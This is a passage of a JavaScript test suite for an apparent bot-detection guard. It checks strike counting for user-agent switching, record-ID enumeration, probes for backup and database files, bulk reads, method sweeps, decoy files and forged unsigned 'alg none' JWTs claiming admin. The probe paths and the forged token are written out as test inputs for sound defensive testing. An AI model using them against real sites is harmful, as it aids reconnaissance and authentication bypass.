  ok('a sign-in with a language header is not counted', strikes(e, '75.0.2.1') === 0);
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.2.2', { 'sec-fetch-site': 'same-origin' }); }
  ok('a sign-in with a fetch-metadata header is not counted', strikes(e, '75.0.2.2') === 0);
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.2.3', { 'sec-fetch-mode': 'navigate' }); }
  ok('any one of the fetch-metadata headers is enough', strikes(e, '75.0.2.3') === 0);
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.2.4', {}, '/login', 'GET'); }
  ok('loading the sign-in page without browser headers is not counted', strikes(e, '75.0.2.4') === 0);
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '75.0.2.5', {}, '/pricing'); }
  ok('a bare POST to a route that is not listed is not counted', strikes(e, '75.0.2.5') === 0);
  for (let i = 0; i < 5; i++) { t += 61000; await post(e, '9.9.9.9'); }
  ok('an allowlisted address is never counted for bare sign-ins', strikes(e, '9.9.9.9') === 0);
  t += 61000; await post(e, '75.0.2.6'); await post(e, '75.0.2.7');
  ok('the one-a-minute limit is per visitor', strikes(e, '75.0.2.6') === 1 && strikes(e, '75.0.2.7') === 1);

  e = mk('shadow'); e.LOGIN_PATHS = '/login'; e.LOGIN_BROWSER_ONLY = 'on';
  for (let i = 0; i < 3; i++) { t += 61000; await post(e, '75.0.3.1'); }
  ok('shadow mode flags repeated bare sign-ins', e.store.has('block:75.0.3.1'));
  t += 61000;
  ok('shadow mode still lets the sign-in through', (await post(e, '75.0.3.1')).status === 200);
  Date.now = realNow;
  originOverride = null;
}

// Change of disguise: refused as a script, back within a minute as a browser on the same path.
{
  const CURL = 'curl/8.5.0', PY = 'Python-urllib/3.12';
  const CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
  const as = (e, ip, ua, path = '/staff') => call(e, path, ip, ua ? { headers: { 'user-agent': ua } } : {});
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;

  let e = mk('block');
  await as(e, '80.0.0.1', PY);
  ok('a refused script alone is not a strike', strikes(e, '80.0.0.1') === 0);
  t += 5000; await as(e, '80.0.0.1', CHROME);
  ok('the same path five seconds later as a browser is one strike', strikes(e, '80.0.0.1') === 1);
  ok('a change of disguise alone does not block', (await as(e, '80.0.0.1', CHROME, '/pricing')).status === 200);
  t += 5000; await as(e, '80.0.0.1', CURL); t += 5000; await as(e, '80.0.0.1', CHROME);
  ok('a second change within ten minutes is not counted again', strikes(e, '80.0.0.1') === 1);
  t += 601000; await as(e, '80.0.0.1', CURL); t += 2000; await as(e, '80.0.0.1', CHROME);
  ok('after ten minutes it counts again', strikes(e, '80.0.0.1') === 2);

  e = mk('block');
  await as(e, '80.0.0.2', PY); t += 61000; await as(e, '80.0.0.2', CHROME);
  ok('a browser more than a minute later is not counted', strikes(e, '80.0.0.2') === 0);

  e = mk('block');
  await as(e, '80.0.0.3', PY); t += 3000; await as(e, '80.0.0.3', CHROME, '/pricing');
  ok('a browser on another path is not counted', strikes(e, '80.0.0.3') === 0);
  t += 3000; await as(e, '80.0.0.3', CHROME);
  ok('the refused path is still remembered after a visit elsewhere', strikes(e, '80.0.0.3') === 1);

  e = mk('block');
  await as(e, '80.0.0.4', CURL, '/pricing'); t += 3000; await as(e, '80.0.0.4', CHROME, '/pricing');
  ok('a script that was not refused, then a browser, is not counted', strikes(e, '80.0.0.4') === 0);
  await as(e, '80.0.0.5', CURL, '/nothing-here'); t += 3000; await as(e, '80.0.0.5', CHROME, '/nothing-here');
  ok('a script answered 404, then a browser, is not counted', strikes(e, '80.0.0.5') === 0);

  e = mk('block');
  await as(e, '80.0.0.6', CHROME); t += 3000; await as(e, '80.0.0.6', 'Mozilla/5.0 (Macintosh) Safari/605.1.15');
  ok('a refused browser that comes back as another browser is not counted', strikes(e, '80.0.0.6') === 0);
  await as(e, '80.0.0.7', PY); t += 3000; await as(e, '80.0.0.7', CURL); t += 3000; await as(e, '80.0.0.7', null);
  ok('a script that comes back as another script, or with no user-agent, is not counted', strikes(e, '80.0.0.7') === 0);
  await as(e, '80.0.0.8', PY); t += 3000; await as(e, '80.0.0.9', CHROME);
  ok('refusal and browser are matched per visitor', strikes(e, '80.0.0.8') + strikes(e, '80.0.0.9') === 0);

  e = mk('block'); e.UA_SWITCH = 'off';
  await as(e, '80.0.0.10', PY); t += 3000; await as(e, '80.0.0.10', CHROME);
  ok('UA_SWITCH = "off" switches the check off', strikes(e, '80.0.0.10') === 0);

  e = mk('block');
  await as(e, '9.9.9.9', PY); t += 3000; await as(e, '9.9.9.9', CHROME);
  ok('an allowlisted address is never counted for a change of disguise', strikes(e, '9.9.9.9') === 0);

  // With other strikes it adds up, and the flag says why.
  e = mk('block');
  await as(e, '80.0.0.11', CURL, '/db.sql'); await as(e, '80.0.0.11', CURL, '/phpmyadmin');
  await as(e, '80.0.0.11', CURL); t += 4000;
  logged.length = 0;
  await as(e, '80.0.0.11', CHROME);
  ok('a change of disguise on top of two other strikes flags the visitor', (await as(e, '80.0.0.11', CHROME, '/pricing')).status === 403);
  const ev = logged.find(l => l.visitor === '80.0.0.11' && l.event === 'flag');
  ok('the flag says why', !!ev && /refused script that came back within a minute calling itself a browser/.test(ev.reason));

  e = mk('shadow');
  await as(e, '80.0.0.12', PY); t += 3000;
  ok('shadow mode passes the browser request through', (await as(e, '80.0.0.12', CHROME)).status === 403 && strikes(e, '80.0.0.12') === 1);

  // The user-agent that is the single word "recon".
  e = mk('block');
  for (let i = 0; i < 3; i++) await as(e, '80.0.1.1', 'recon', '/pricing');
  ok('3 requests from a client that calls itself "recon" flag the visitor', (await call(e, '/', '80.0.1.1')).status === 403);
  for (let i = 0; i < 5; i++) await as(e, '80.0.1.2', 'Reconcile/2.0 (+https://shop.example)', '/pricing');
  for (let i = 0; i < 5; i++) await as(e, '80.0.1.3', 'Mozilla/5.0 (X11; Linux x86_64) ReconTool', '/pricing');
  ok('a longer name that only contains "recon" is not counted', strikes(e, '80.0.1.2') + strikes(e, '80.0.1.3') === 0);
  Date.now = realNow;
}

// Walks through numbered records: many numbers in a row on one route within a minute.
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const walk = async (e, ip, numbers, to = n => '/invoice/' + n, init) => {
    for (const n of numbers) await call(e, to(n), ip, init);
  };
  const range = (from, count, step = 1) => Array.from({ length: count }, (_, i) => from + i * step);
  // The test origin answers 404 for unknown paths; here the numbered routes exist.
  originOverride = p => /^\/(invoice|sessions|doc|api\/items|img|video|feed)\b/.test(p) ? new Response('record', { status: 200 }) : null;

  let e = mk('block');
  await walk(e, '81.0.0.1', range(1, 29));
  ok('29 numbered records in a row is under the threshold', strikes(e, '81.0.0.1') === 0);
  await walk(e, '81.0.0.1', [30]);
  ok('30 numbered records in a row within a minute is one strike', strikes(e, '81.0.0.1') === 1);
  ok('a walk alone does not block', (await call(e, '/pricing', '81.0.0.1')).status === 200);
  await walk(e, '81.0.0.1', range(31, 200));
  ok('a longer walk within ten minutes is not counted again', strikes(e, '81.0.0.1') === 1);
  ok('still not blocked after a long walk', (await call(e, '/pricing', '81.0.0.1')).status === 200);

  e = mk('block');
  await walk(e, '81.0.0.2', range(1, 40), n => '/doc?invoice=' + n);
  ok('numbers in a query value count the same way', strikes(e, '81.0.0.2') === 1);
  await walk(e, '81.0.0.3', range(0, 40), n => '/sessions/session-' + String(n).padStart(12, '0'));
  ok('zero-padded numbers at the end of a name count', strikes(e, '81.0.0.3') === 1);
  await walk(e, '81.0.0.4', range(40, 40).reverse());
  ok('a walk downwards counts', strikes(e, '81.0.0.4') === 1);
  await walk(e, '81.0.0.5', [...range(2, 20, 2), ...range(1, 20, 2)]);
  ok('a walk out of order counts', strikes(e, '81.0.0.5') === 1);
  await walk(e, '81.0.0.6', range(1, 40), n => '/api/items?page=' + n + '&size=50');
  ok('another value after the number does not hide the walk', strikes(e, '81.0.0.6') === 1);

  e = mk('block');
  await walk(e, '81.0.1.1', range(1000, 40, 97));
  ok('40 records scattered over thousands are not a walk', strikes(e, '81.0.1.1') === 0);
  await walk(e, '81.0.1.2', [...range(1, 20), ...range(1, 20), ...range(1, 20)]);
  ok('the same 20 records asked for again and again are not a walk', strikes(e, '81.0.1.2') === 0);
  await walk(e, '81.0.1.3', range(1, 60), n => '/img/' + n + '.jpg');
  await walk(e, '81.0.1.3', range(1, 60), n => '/video/seg-' + n + '.ts');
  await walk(e, '81.0.1.3', range(1, 60), n => '/img/photo.jpg?v=' + n);
  ok('numbered files with an extension are not counted', strikes(e, '81.0.1.3') === 0);
  await walk(e, '81.0.1.4', range(1766500000000, 60), n => '/feed?_=' + n);
  await walk(e, '81.0.1.4', range(1766500000000, 60), n => '/feed/' + n);
  ok('13-digit numbers (timestamps) are not counted', strikes(e, '81.0.1.4') === 0);
  await walk(e, '81.0.1.5', range(1, 60), n => '/invoice/' + n, { method: 'POST' });
  ok('only GET requests are counted', strikes(e, '81.0.1.5') === 0);
  for (let i = 1; i <= 25; i++) { await call(e, '/invoice/' + i, '81.0.1.6'); await call(e, '/doc?invoice=' + i, '81.0.1.6'); }
  ok('numbers are counted per route, not across routes', strikes(e, '81.0.1.6') === 0);
  for (let i = 1; i <= 40; i++) await call(e, '/invoice/' + i, '81.0.1.' + (10 + i % 2));
  ok('numbers are counted per visitor, not together', strikes(e, '81.0.1.10') + strikes(e, '81.0.1.11') === 0);
  for (let i = 1; i <= 40; i++) { await call(e, '/invoice/' + i, '81.0.1.12'); await call(e, '/pricing', '81.0.1.12'); await call(e, '/img/logo.png', '81.0.1.12'); }
  ok('ordinary requests in between do not hide a walk', strikes(e, '81.0.1.12') === 1);

  e = mk('block');
  const before = e.puts;
  await walk(e, '81.0.2.1', range(1, 49), n => '/missing-record/' + n);
  ok('numbers that are not there are left to the path-guessing check', strikes(e, '81.0.2.1') === 0 && e.puts === before);

  e = mk('block');
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  for (let i = 1; i <= 60; i++) { t += 3000; await call(e, '/invoice/' + i, '81.0.3.1'); }
  ok('the same walk at 20 records a minute is not counted', strikes(e, '81.0.3.1') === 0);
  Date.now = realNow;

  e = mk('block'); e.ID_WALK = '0';
  await walk(e, '81.0.4.1', range(1, 100));
  ok('ID_WALK = "0" switches the check off', strikes(e, '81.0.4.1') === 0);
  e = mk('block'); e.ID_WALK = '5';
  await walk(e, '81.0.4.2', range(1, 100));
  ok('a value under 10 counts as off', strikes(e, '81.0.4.2') === 0);
  e = mk('block'); e.ID_WALK = '12';
  await walk(e, '81.0.4.3', range(1, 12));
  ok('ID_WALK sets the number', strikes(e, '81.0.4.3') === 1);

  e = mk('block');
  await walk(e, '9.9.9.9', range(1, 100));
  ok('an allowlisted address is never counted for a walk', strikes(e, '9.9.9.9') === 0);

  // With other strikes it adds up, and the flag says why.
  e = mk('block');
  await call(e, '/db.sql', '81.0.5.1'); await call(e, '/phpmyadmin', '81.0.5.1');
  logged.length = 0;
  await walk(e, '81.0.5.1', range(1, 30));
  ok('a walk on top of two other strikes flags the visitor', (await call(e, '/pricing', '81.0.5.1')).status === 403);
  const ev = logged.find(l => l.visitor === '81.0.5.1' && l.event === 'flag');
  ok('the flag says how many records', !!ev && /30 numbered records in a row on one route within a minute/.test(ev.reason));

  e = mk('shadow');
  await walk(e, '81.0.6.1', range(1, 30));
  ok('shadow mode counts the walk and keeps answering', strikes(e, '81.0.6.1') === 1 && (await call(e, '/invoice/31', '81.0.6.1')).status === 200);
  originOverride = null;
}

// Stored-data files, backup folders and open AI-service addresses count as scanner-style misses.
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  let e = mk('block');
  const data = ['/backup/session_store.pkl', '/data/app.sqlite', '/db/prod.sqlite3', '/users.db', '/site.dump',
    '/www.tgz', '/site.7z', '/old.rar', '/home.tar.bz2', '/cache/model.pickle', '/backup', '/backups/2026/full',
    '/static/backup/latest'];
  let n = 0;
  for (const p of data) {
    const ip = '82.0.0.' + (++n);
    await call(e, p, ip);
    ok('a miss on ' + p + ' is one strike', strikes(e, ip) === 1);
  }
  const ai = ['/mcp', '/mcp/sse', '/v1/models', '/api/tags', '/api/v1/chatflows', '/api/2.0/mlflow/experiments/search',
    '/ajax-api/2.0/mlflow/runs/search', '/MCP/'];
  for (const p of ai) {
    const ip = '82.0.1.' + (++n);
    await call(e, p, ip);
    ok('a miss on ' + p + ' is one strike', strikes(e, ip) === 1);
  }
  // Look-alikes that are ordinary pages or files.
  const plain = ['/backup-solutions', '/blog/backups-explained', '/products/db', '/pickles', '/dbs/list', '/mcps',
    '/docs/mcp', '/shop/v1/models', '/api/tagsets', '/api/v1/chatflow', '/photos/7z-review', '/dump-truck'];
  for (const p of plain) {
    const ip = '82.0.2.' + (++n);
    await call(e, p, ip);
    ok('an ordinary 404 on ' + p + ' is not a strike', strikes(e, ip) === 0);
  }

  // A site that really serves such a file or runs such a service is not affected.
  originOverride = p => (p === '/downloads/catalogue.db' || p === '/mcp' || p === '/v1/models') ? new Response('ok') : null;
  for (const p of ['/downloads/catalogue.db', '/mcp', '/v1/models']) await call(e, p, '82.0.3.1');
  ok('answered data-file and AI-service requests are not strikes', strikes(e, '82.0.3.1') === 0);
  // A refusal counts like a miss.
  originOverride = p => p === '/backup/db.sqlite' ? new Response('no', { status: 403 }) : null;
  await call(e, '/backup/db.sqlite', '82.0.3.2');
  ok('a 403 on a stored-data path is one strike', strikes(e, '82.0.3.2') === 1);
  originOverride = null;

  // Three of them flag, and the flag reads like any other probe flag.
  logged.length = 0;
  for (const p of ['/backup/session_store.pkl', '/v1/models', '/app.sqlite']) await call(e, p, '82.0.4.1');
  ok('three such misses flag the visitor', (await call(e, '/pricing', '82.0.4.1')).status === 403);
  const ev = logged.find(l => l.visitor === '82.0.4.1' && l.event === 'flag');
  ok('the flag is worded as probes for sensitive paths', !!ev && /3 probes for sensitive paths/.test(ev.reason));

  // The AI-service addresses can be switched off; stored-data files still count.
  e = mk('block'); e.AI_PROBES = 'off';
  for (const p of ai) await call(e, p, '82.0.5.1');
  ok('AI_PROBES = "off" stops counting AI-service addresses', strikes(e, '82.0.5.1') === 0);
  await call(e, '/users.db', '82.0.5.1');
  ok('stored-data files still count with AI_PROBES off', strikes(e, '82.0.5.1') === 1);
  e = mk('block'); e.AI_PROBES = 'OFF';
  await call(e, '/mcp', '82.0.5.2');
  ok('AI_PROBES is read without regard to case', strikes(e, '82.0.5.2') === 0);

  e = mk('block');
  for (const p of ['/users.db', '/mcp', '/backup']) await call(e, p, '9.9.9.9');
  ok('an allowlisted address is never counted for these', strikes(e, '9.9.9.9') === 0 && !e.store.has('block:9.9.9.9'));

  e = mk('shadow');
  for (const p of ['/users.db', '/mcp', '/backup']) await call(e, p, '82.0.6.1');
  ok('shadow mode records the flag and keeps answering', e.store.has('block:82.0.6.1') && (await call(e, '/pricing', '82.0.6.1')).status === 200);
}

// Bulk reads: many answered GET requests on the owner's sensitive routes within a minute.
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const read = async (e, ip, count, to = i => '/api/export?cursor=c' + i.toString(36), init) => {
    for (let i = 0; i < count; i++) await call(e, to(i), ip, init);
  };
  const mkS = (mode = 'block') => { const e = mk(mode); e.SENSITIVE_PATHS = '/api/export,/api/customers/*'; return e; };
  originOverride = p => /^\/api\/(export|customers|public)\b/.test(p) ? new Response('rows', { status: 200 }) : null;

  let e = mkS();
  await read(e, '83.0.0.1', 119);
  ok('119 answered reads on a sensitive route are not counted', strikes(e, '83.0.0.1') === 0);
  await read(e, '83.0.0.1', 1);
  ok('the 120th within a minute is one strike', strikes(e, '83.0.0.1') === 1);
  ok('bulk reads alone do not block', (await call(e, '/pricing', '83.0.0.1')).status === 200);
  await read(e, '83.0.0.1', 600);
  ok('more reads within ten minutes are not counted again', strikes(e, '83.0.0.1') === 1);
  ok('still not blocked after 700 reads', (await call(e, '/api/export', '83.0.0.1')).status === 200);

  await read(e, '83.0.0.2', 150, i => '/api/customers/' + (i * 7919 % 100003) + '/documents');
  ok('routes listed with a trailing * are counted', strikes(e, '83.0.0.2') === 1);
  await read(e, '83.0.0.3', 300, i => '/api/public?cursor=p' + i);
  ok('fast reads on a route that is not listed are not counted', strikes(e, '83.0.0.3') === 0);
  await read(e, '83.0.0.4', 300, undefined, { method: 'POST' });
  ok('only GET requests are counted', strikes(e, '83.0.0.4') === 0);
  for (let i = 0; i < 150; i++) await call(e, '/api/export?c=x' + i, '83.0.0.' + (10 + i % 2));
  ok('reads are counted per visitor, not together', strikes(e, '83.0.0.10') + strikes(e, '83.0.0.11') === 0);
  for (let i = 0; i < 130; i++) { await call(e, '/api/export?c=x' + i, '83.0.0.12'); await call(e, '/pricing', '83.0.0.12'); }
  ok('ordinary requests in between do not hide the reads', strikes(e, '83.0.0.12') === 1);

  // Refused, missing or unchanged answers are not reads.
  e = mkS();
  originOverride = p => /^\/api\/export/.test(p) ? new Response(null, { status: 304 }) : null;
  await read(e, '83.0.1.1', 300, () => '/api/export');
  ok('answers that say "not modified" are not counted', strikes(e, '83.0.1.1') === 0);
  originOverride = p => /^\/api\/export/.test(p) ? new Response('gone', { status: 404 }) : null;
  const before = e.puts;
  await read(e, '83.0.1.2', 40, () => '/api/export');
  ok('reads answered 404 are not counted', strikes(e, '83.0.1.2') === 0 && e.puts === before);
  originOverride = p => /^\/api\/(export|customers|public)\b/.test(p) ? new Response('rows', { status: 200 }) : null;

  // Nothing listed, nothing counted; the number can be changed or switched off.
  e = mk('block');
  await read(e, '83.0.2.1', 300);
  ok('nothing is counted while SENSITIVE_PATHS is empty', strikes(e, '83.0.2.1') === 0 && e.puts === 0);
  e = mkS(); e.SENSITIVE_READS = '0';
  await read(e, '83.0.2.2', 300);
  ok('SENSITIVE_READS = "0" switches the check off', strikes(e, '83.0.2.2') === 0);
  e = mkS(); e.SENSITIVE_READS = '5';
  await read(e, '83.0.2.3', 300);
  ok('a value under 10 counts as off', strikes(e, '83.0.2.3') === 0);
  e = mkS(); e.SENSITIVE_READS = 'lots';
  await read(e, '83.0.2.4', 300);
  ok('a value that is not a number counts as off', strikes(e, '83.0.2.4') === 0);
  e = mkS(); e.SENSITIVE_READS = '20';
  await read(e, '83.0.2.5', 19);
  ok('a lower number: 19 of 20 is not counted', strikes(e, '83.0.2.5') === 0);
  await read(e, '83.0.2.5', 1);
  ok('a lower number: the 20th is one strike', strikes(e, '83.0.2.5') === 1);

  // Slow reading is not counted; the ten-minute pause ends.
  e = mkS();
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  for (let i = 0; i < 300; i++) { t += 1000; await call(e, '/api/export?c=x' + i, '83.0.3.1'); }
  ok('one read a second for five minutes is not counted', strikes(e, '83.0.3.1') === 0);
  await read(e, '83.0.3.2', 120);
  t += 601000;
  e.store.delete('strikes:83.0.3.2');
  await read(e, '83.0.3.2', 120);
  ok('a new run after ten minutes is counted again', strikes(e, '83.0.3.2') === 1);
  Date.now = realNow;

  // With two other strikes it flags, and the flag says what was seen.
  e = mkS();
  logged.length = 0;
  for (const p of ['/.svn/entries', '/db.sql']) await call(e, p, '83.0.4.1');
  await read(e, '83.0.4.1', 120);
  ok('two probes and a run of bulk reads flag the visitor', (await call(e, '/pricing', '83.0.4.1')).status === 403);
  const ev = logged.find(l => l.visitor === '83.0.4.1' && l.event === 'flag');
  ok('the flag names the bulk reads', !!ev && /3 strikes, the last one 120 answered reads within a minute on routes marked sensitive/.test(ev.reason));

  e = mkS();
  await read(e, '9.9.9.9', 300);
  ok('an allowlisted address is never counted for bulk reads', strikes(e, '9.9.9.9') === 0 && !e.store.has('block:9.9.9.9'));
  originOverride = null;
}

// Every write method on one path: three different ones answered 404 or 405 within a minute is
// one strike, at most once in ten minutes, never a flag by itself.
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const w = (e, ip, method, path = '/api/items/7') => call(e, path, ip, { method });
  let e = mk('block');
  await w(e, '90.0.0.1', 'POST'); await w(e, '90.0.0.1', 'PUT');
  ok('two write methods on a missing path are not a strike', strikes(e, '90.0.0.1') === 0);
  await w(e, '90.0.0.1', 'PUT'); await w(e, '90.0.0.1', 'POST');
  ok('repeating the same two is not a strike', strikes(e, '90.0.0.1') === 0);
  await w(e, '90.0.0.1', 'DELETE');
  ok('a third write method on the same path is one strike', strikes(e, '90.0.0.1') === 1);
  for (const m of ['POST', 'PUT', 'PATCH', 'DELETE']) await w(e, '90.0.0.1', m, '/api/items/8');
  ok('a second sweep within ten minutes is not counted again', strikes(e, '90.0.0.1') === 1);
  ok('a sweep alone does not block', (await call(e, '/pricing', '90.0.0.1')).status === 200);

  await w(e, '90.0.0.2', 'POST', '/a'); await w(e, '90.0.0.2', 'PUT', '/b'); await w(e, '90.0.0.2', 'DELETE', '/c');
  ok('three methods on three different paths are not a sweep', strikes(e, '90.0.0.2') === 0);
  for (const m of ['GET', 'HEAD', 'OPTIONS', 'POST', 'PUT']) await w(e, '90.0.0.3', m);
  ok('GET, HEAD and OPTIONS are not counted as write methods', strikes(e, '90.0.0.3') === 0);
  for (const m of ['POST', 'PUT', 'PATCH', 'DELETE']) await w(e, '90.0.0.4', m, '/pricing');
  ok('writes the site accepts are not a sweep', strikes(e, '90.0.0.4') === 0);
  originOverride = p => p === '/api/readonly' ? new Response('no', { status: 405 }) : null;
  for (const m of ['POST', 'PATCH', 'DELETE']) await w(e, '90.0.0.5', m, '/api/readonly');
  originOverride = null;
  ok('methods answered 405 are counted too', strikes(e, '90.0.0.5') === 1);
  for (const m of ['POST', 'PUT', 'PATCH', 'DELETE']) await w(e, '9.9.9.9', m);
  ok('an allowlisted address is never counted for a sweep', strikes(e, '9.9.9.9') === 0);

  e = mk('block'); e.METHOD_SWEEP = 'off';
  for (const m of ['POST', 'PUT', 'PATCH', 'DELETE']) await w(e, '90.0.0.6', m);
  ok('METHOD_SWEEP = "off" switches the check off', strikes(e, '90.0.0.6') === 0);

  // With two earlier strikes the sweep completes the flag, and the flag names the methods.
  e = mk('block');
  await call(e, '/.svn/entries', '90.0.0.7'); await call(e, '/db.sql', '90.0.0.7');
  logged.length = 0;
  for (const m of ['PUT', 'PATCH', 'DELETE']) await w(e, '90.0.0.7', m);
  ok('two probes and a sweep flag the visitor', (await call(e, '/pricing', '90.0.0.7')).status === 403);
  const ev = logged.find(l => l.visitor === '90.0.0.7' && l.event === 'flag');
  ok('the flag names the methods', !!ev && /3 write methods \(DELETE, PATCH, PUT\) tried on one path/.test(ev.reason));

  // The window is one minute.
  const realNow = Date.now;
  try {
    e = mk('block');
    let t = realNow();
    Date.now = () => t;
    await w(e, '90.0.0.8', 'POST'); await w(e, '90.0.0.8', 'PUT');
    t += 61000;
    await w(e, '90.0.0.8', 'DELETE');
    ok('a third method more than a minute later is not a sweep', strikes(e, '90.0.0.8') === 0);
  } finally { Date.now = realNow; }
}

// Unsigned sign-in token: a JWT whose first part says alg "none" is one strike per request,
// in the Authorization header or in a token query value. The misspelt fork name counts as a tool.
{
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const b64 = o => Buffer.from(typeof o === 'string' ? o : JSON.stringify(o)).toString('base64url');
  const jwt = (head, sig = '') => b64(head) + '.' + b64({ sub: 'admin' }) + '.' + sig;
  const none = jwt({ alg: 'none', typ: 'JWT' });
  const bearer = (e, ip, tok, path = '/pricing') => call(e, path, ip, { headers: { authorization: 'Bearer ' + tok } });
  let e = mk('block');
  await bearer(e, '91.0.0.1', none);
  ok('an unsigned token in the Authorization header is one strike', strikes(e, '91.0.0.1') === 1);
  ok('one unsigned token does not block', (await call(e, '/pricing', '91.0.0.1')).status === 200);
  await bearer(e, '91.0.0.2', jwt({ alg: 'NoNe' }));
  ok('other spellings of "none" count too', strikes(e, '91.0.0.2') === 1);
  await bearer(e, '91.0.0.3', none, '/staff');
  ok('it counts whatever the site answers', strikes(e, '91.0.0.3') === 1);
  await bearer(e, '91.0.0.4', jwt({ alg: 'HS256', typ: 'JWT' }, 'c2lnbmF0dXJl'));
  await bearer(e, '91.0.0.4', jwt({ alg: 'RS256' }, 'c2lnbmF0dXJl'));
  ok('a signed token is not a strike', strikes(e, '91.0.0.4') === 0);
  await bearer(e, '91.0.0.5', 'sk_live_not-a-jwt');
  await bearer(e, '91.0.0.5', 'eyJub3QganNvbg.x.y');
  await bearer(e, '91.0.0.5', b64('{"alg":"none"') + '.e30.');
  await bearer(e, '91.0.0.5', b64({ alg: 5 }) + '.e30.');
  await bearer(e, '91.0.0.5', b64({ alg: 'none' }));
  ok('other keys, broken tokens and a lone first part are not strikes', strikes(e, '91.0.0.5') === 0);
  await call(e, '/pricing', '91.0.0.6', { headers: { authorization: 'Basic ' + b64('none:none') } });
  ok('a Basic sign-in header is not looked at', strikes(e, '91.0.0.6') === 0);
  for (const name of ['jwt', 'token', 'access_token', 'id_token']) await call(e, '/sso?' + name + '=' + none, '91.0.0.7');
  ok('an unsigned token in a token query value counts', (await call(e, '/pricing', '91.0.0.7')).status === 403);
  await call(e, '/pricing?note=' + none + '&token=abc', '91.0.0.8');
  ok('other query values are not read for tokens', strikes(e, '91.0.0.8') === 0);
  await bearer(e, '9.9.9.9', none);
  ok('an allowlisted address is never counted for an unsigned token', strikes(e, '9.9.9.9') === 0);
  ok('the token reaches no log line', !logged.some(l => JSON.stringify(l).includes(none)));

  e = mk('block');
  logged.length = 0;
  for (let i = 0; i < 3; i++) await bearer(e, '91.0.0.9', none);
  ok('three unsigned tokens flag the visitor', (await call(e, '/pricing', '91.0.0.9')).status === 403);
  const ev = logged.find(l => l.visitor === '91.0.0.9' && l.event === 'flag');
  ok('the flag says why', !!ev && /a sign-in token that says it is not signed/.test(ev.reason));
  ok('the flag does not carry the token', !!ev && !JSON.stringify(ev).includes(none.slice(0, 20)));

  e = mk('shadow');
  for (let i = 0; i < 4; i++) await bearer(e, '91.0.0.10', none);
  ok('shadow mode flags but still passes the request', e.store.has('block:91.0.0.10') && (await call(e, '/pricing', '91.0.0.10')).status === 200);

  e = mk('block'); e.UNSIGNED_TOKEN = 'off';
  for (let i = 0; i < 4; i++) await bearer(e, '91.0.0.11', none);
  ok('UNSIGNED_TOKEN = "off" switches the check off', strikes(e, '91.0.0.11') === 0);

  e = mk('block');
  const before = originCalls;
  await bearer(e, '91.0.0.12', none);
  ok('the request still goes to the site exactly once', originCalls === before + 1);

  e = mk('block');
  await call(e, '/pricing', '91.0.0.13', { headers: { 'user-agent': 'Mozilla/5.0 (compatible; scopesweaver-recon)' } });
  ok('the misspelt fork name "scopesweaver" counts as a self-named tool', strikes(e, '91.0.0.13') === 1);
  await call(e, '/pricing', '91.0.0.14', { headers: { 'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) scopeweaver-i105832' } });
  ok('the usual spelling still counts', strikes(e, '91.0.0.14') === 1);
  await call(e, '/pricing', '91.0.0.15', { headers: { 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0 Safari/537.36' } });
  ok('an ordinary browser is not a strike', strikes(e, '91.0.0.15') === 0);
}

// HEAD on a decoy: headers and size like the file, no content, and still a flag.
{
  let e = mk('block');
  const got = await call(e, '/.env', '92.0.0.1');
  const size = new TextEncoder().encode(await got.text()).length;
  e = mk('block');
  const head = await call(e, '/.env', '92.0.0.1', { method: 'HEAD' });
  ok('HEAD on a decoy answers 200 with no content', head.status === 200 && (await head.text()) === '');
  ok('HEAD on a decoy gives the size the file has', head.headers.get('content-length') === String(size) && size > 0);
  ok('HEAD on a decoy keeps the file headers', !!head.headers.get('last-modified') && !!head.headers.get('content-type'));
  ok('HEAD on a decoy flags the visitor', (await call(e, '/pricing', '92.0.0.1')).status === 403);
  ok('GET on a decoy still carries the file', size > 0 && got.headers.get('content-type') === head.headers.get('content-type'));

  e = mk('shadow');
  await call(e, '/.env', '92.0.0.2');
  const again = await call(e, '/.env', '92.0.0.2', { method: 'HEAD' });
  ok('shadow mode: a flagged visitor\'s HEAD on a decoy has no content either', again.status === 200 && (await again.text()) === '');

  e = mk('block');
  const page = await call(e, '/wp-login.php', '92.0.0.3', { method: 'HEAD' });
  ok('HEAD on a decoy page has no content and no file date', (await page.text()) === '' && !page.headers.get('last-modified'));
  const before = originCalls;
  await call(e, '/pricing', '92.0.0.4', { method: 'HEAD' });
  ok('HEAD on an ordinary page still goes to the site', originCalls === before + 1);
}

// STRIKE_SECONDS: how long a strike is remembered.
{
  const ttls = e => { const seen = []; const put = e.GUARD.put; e.GUARD.put = async (k, v, o) => { if (k.startsWith('strikes:')) seen.push(o.expirationTtl); return put(k, v, o); }; return seen; };
  let e = mk('block');
  let seen = ttls(e);
  await call(e, '/wp-config.php.bak', '93.0.0.1');
  ok('a strike is remembered ten minutes by default', seen.length === 1 && seen[0] === 600);
  for (const [set, want] of [['21600', 21600], ['5', 60], ['999999', 86400], ['abc', 600], ['', 600]]) {
    e = mk('block'); e.STRIKE_SECONDS = set; seen = ttls(e);
    await call(e, '/wp-config.php.bak', '93.0.0.2');
    ok(`STRIKE_SECONDS = "${set}" remembers a strike ${want} seconds`, seen.length === 1 && seen[0] === want);
  }
  e = mk('block'); e.STRIKE_SECONDS = '21600';
  for (let i = 0; i < 3; i++) await call(e, '/wp-config.php.bak', '93.0.0.3');
  ok('three strikes still flag with a longer memory', (await call(e, '/pricing', '93.0.0.3')).status === 403);
  ok('the flag itself still lasts BLOCK_SECONDS, not STRIKE_SECONDS', e.store.has('block:93.0.0.3'));
